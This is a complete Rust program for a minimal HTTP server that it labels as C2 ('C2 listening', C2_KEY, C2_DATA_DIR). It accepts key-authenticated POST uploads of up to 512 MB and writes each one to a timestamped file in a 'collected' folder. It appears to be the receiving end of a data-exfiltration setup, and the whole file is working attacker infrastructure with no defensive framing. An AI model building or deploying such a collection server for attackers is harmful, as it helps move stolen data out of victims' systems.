use std::env;
use std::fs;
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::thread;
use std::time::{SystemTime, UNIX_EPOCH};

const MAX_BODY: usize = 512 * 1024 * 1024;

fn find(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    haystack.windows(needle.len()).position(|w| w == needle)
}

fn utc_stamp() -> String {
    let secs = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0);
    let days = secs.div_euclid(86400);
    let sod = secs.rem_euclid(86400);
    let (y, m, d) = civil_from_days(days);
    format!(
        "{:04}{:02}{:02}_{:02}{:02}{:02}",
        y,
        m,
        d,
        sod / 3600,
        (sod % 3600) / 60,
        sod % 60
    )
}

// Howard Hinnant's civil_from_days (days since 1970-01-01 -> y, m, d).
fn civil_from_days(z: i64) -> (i64, i64, i64) {
    let z = z + 719468;
    let era = if z >= 0 { z } else { z - 146096 } / 146097;
    let doe = z - era * 146097;
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
    let y = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = mp + if mp < 10 { 3 } else { -9 };
    (
        y + if m <= 2 { 1 } else { 0 },
        m,
        d,
    )
}

fn respond(stream: &mut TcpStream, status: u16, reason: &str, body: &[u8]) {
    let head = format!(
        "HTTP/1.1 {} {}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
        status,
        reason,
        body.len()
    );
    let _ = stream.write_all(head.as_bytes());
    let _ = stream.write_all(body);
    let _ = stream.flush();
}

fn save(out: &Path, endpoint: &str, body: &[u8]) -> Option<PathBuf> {
    let stamp = utc_stamp();
    let pid = std::process::id();
    let mut path = out.join(format!("{}_{}_{}", stamp, pid, endpoint));
    let mut n = 1;
    while path.exists() {
        path = out.join(format!("{}_{}_{}_{}", stamp, pid, n, endpoint));
        n += 1;
    }
    let mut file = fs::File::create(&path).ok()?;
    file.write_all(body).ok()?;
    Some(path)
}

fn handle(mut stream: TcpStream, key: Arc<String>, out: Arc<PathBuf>) -> std::io::Result<()> {
    let mut buf: Vec<u8> = Vec::with_capacity(4096);
    let mut tmp = [0u8; 8192];
    let header_end;
    loop {
        let n = stream.read(&mut tmp)?;
        if n == 0 {
            return Ok(());
        }
        buf.extend_from_slice(&tmp[..n]);
        if let Some(pos) = find(&buf, b"\r\n\r\n") {
            header_end = pos;
            break;
        }
        if buf.len() > 64 * 1024 {
            return Ok(());
        }
    }

    let head = String::from_utf8_lossy(&buf[..header_end]).to_string();
    let mut lines = head.split("\r\n");
    let request_line = lines.next().unwrap_or("");
    let mut parts = request_line.split_whitespace();
    let method = parts.next().unwrap_or("");
    let target = parts.next().unwrap_or("/");

    let mut content_length: usize = 0;
    let mut header_key: Option<String> = None;
    for line in lines {
        if let Some((name, value)) = line.split_once(':') {
            let name_l = name.trim().to_ascii_lowercase();
            let value = value.trim();
            if name_l == "content-length" {
                content_length = value.parse().unwrap_or(0);
            } else if name_l == "x-key" {
                header_key = Some(value.to_string());
            }
        }
    }
    if content_length > MAX_BODY {
        respond(&mut stream, 413, "Payload Too Large", b"");
        return Ok(());
    }

    let path = target.split('?').next().unwrap_or("/");
    let mut body: Vec<u8> = buf[header_end + 4..].to_vec();
    if content_length > 0 {
        body.truncate(content_length);
        while body.len() < content_length {
            let want = (content_length - body.len()).min(tmp.len());
            let n = stream.read(&mut tmp[..want])?;
            if n == 0 {
                break;
            }
            body.extend_from_slice(&tmp[..n]);
        }
    } else {
        body.clear();
    }

    match method {
        "GET" | "HEAD" => {
            if path == "/healthz" {
                respond(&mut stream, 200, "OK", b"ok");
            } else {
                respond(&mut stream, 404, "Not Found", b"");
            }
        }
        "POST" => {
            if header_key.as_deref() != Some(key.as_str()) {
                respond(&mut stream, 403, "Forbidden", b"");
                return Ok(());
            }
            let last = path.rsplit('/').next().unwrap_or("");
            let cleaned: String = last
                .to_ascii_lowercase()
                .chars()
                .filter(|c| c.is_ascii_alphabetic())
                .take(24)
                .collect();
            let endpoint = if cleaned.is_empty() {
                "misc".to_string()
            } else {
                cleaned
            };
            match save(&out, &endpoint, &body) {
                Some(saved) => {
                    println!(
                        "+ {:<12} {:>8} bytes -> {}",
                        endpoint,
                        body.len(),
                        saved.display()
                    );
                    respond(&mut stream, 200, "OK", b"");
                }
                None => respond(&mut stream, 500, "Internal Server Error", b""),
            }
        }
        _ => respond(&mut stream, 501, "Not Implemented", b""),
    }
    Ok(())
}

fn main() {
    let key = Arc::new(env::var("C2_KEY").unwrap_or_else(|_| "changeme123".to_string()));
    let out = Arc::new(PathBuf::from(
        env::var("C2_DATA_DIR").unwrap_or_else(|_| "collected".to_string()),
    ));
    if let Err(e) = fs::create_dir_all(out.as_path()) {
        eprintln!("cannot create {}: {}", out.display(), e);
        std::process::exit(1);
    }
    let abs = fs::canonicalize(out.as_path()).unwrap_or_else(|_| (*out).clone());
    let listener = TcpListener::bind("0.0.0.0:8080").expect("bind 0.0.0.0:8080");
    println!(
        "C2 listening on :8080, writing to {}/",
        abs.display()
    );
    for stream in listener.incoming() {
        match stream {
            Ok(s) => {
                let key = Arc::clone(&key);
                let out = Arc::clone(&out);
                thread::spawn(move || {
                    let _ = handle(s, key, out);
                });
            }
            Err(_) => {}
        }
    }
}
